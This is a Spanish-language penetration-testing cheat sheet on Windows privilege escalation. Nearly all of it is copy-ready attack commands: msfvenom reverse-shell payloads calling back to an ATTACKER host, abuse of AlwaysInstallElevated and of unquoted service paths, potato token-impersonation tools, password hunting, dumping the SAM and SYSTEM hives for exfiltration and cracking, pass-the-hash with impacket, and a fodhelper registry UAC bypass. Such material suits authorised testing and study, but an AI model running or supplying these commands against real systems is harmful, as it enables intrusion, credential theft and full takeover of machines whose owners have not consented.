# 🪟 Privilege Escalation — Windows

**Tags:** privesc, windows, post-exploitation, escalation

---

## Enumeración Inicial

```powershell
whoami /all
net user %username%
net localgroup administrators
systeminfo
wmic qfe list brief                     # Patches instalados
wmic service list brief                 # Servicios
Get-ChildItem "C:\Program Files" -Force
dir "C:\Program Files (x86)"
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
```

## AlwaysInstallElevated

```powershell
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# Exploit (si ambas son 1)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f msi > shell.msi
msiexec /quiet /qn /i shell.msi
```

## Token Impersonation (SeImpersonatePrivilege)

```powershell
# Verificar privilegios
whoami /priv

# Herramientas de potato
.\PrintSpoofer.exe -i -c cmd
.\JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe"
.\GodPotato.exe -cmd "cmd /c whoami"
```

## Credenciales en Claro

```powershell
# Archivos comunes
dir /s *pass* == *cred* == *vnc* == *.config 2>nul
findstr /si password *.xml *.ini *.txt *.config
reg query HKLM /f password /t REG_SZ /s

# Credenciales WinRM/WMI guardadas
cmdkey /list

# SAM y SYSTEM (requiere SYSTEM)
reg save HKLM\SAM sam.hive
reg save HKLM\SYSTEM system.hive
# → Exfiltrar y crackear con impacket-secretsdump
```

## Rutas de Servicio sin Comillas

```powershell
wmic service get name,pathname | findstr /i /v "C:\Windows" | findstr /i /v """

# Exploit: crear binario en ruta parcial
# Ej: C:\Program Files\My Service\vuln.exe
# Crear: C:\Program.exe
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f exe -o "C:\Program.exe"
sc stop "MyService" && sc start "MyService"
```

## Pass-the-Hash

```bash
# Con impacket
impacket-psexec Administrator@TARGET -hashes :NTLM_HASH
evil-winrm -i TARGET -u Administrator -H NTLM_HASH
impacket-wmiexec TARGET -hashes :NTLM_HASH
```

## Bypass UAC

```powershell
# Fodhelper (Windows 10)
New-Item "HKCU:\software\classes\ms-settings\shell\open\command" -Force
New-ItemProperty -Path "HKCU:\software\classes\ms-settings\shell\open\command" -Name "DelegateExecute" -Value "" -Force
Set-ItemProperty -Path "HKCU:\software\classes\ms-settings\shell\open\command" -Name "(default)" -Value "cmd /k whoami" -Force
Start-Process "C:\Windows\System32\fodhelper.exe" -WindowStyle Hidden
```

## Herramientas Automáticas

```powershell
# WinPEAS
.\winPEASx64.exe

# PowerUp
Import-Module PowerUp.ps1; Invoke-AllChecks

# Seatbelt
.\Seatbelt.exe -group=all
```

## Referencias

- https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation
- https://lolbas-project.github.io/
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md
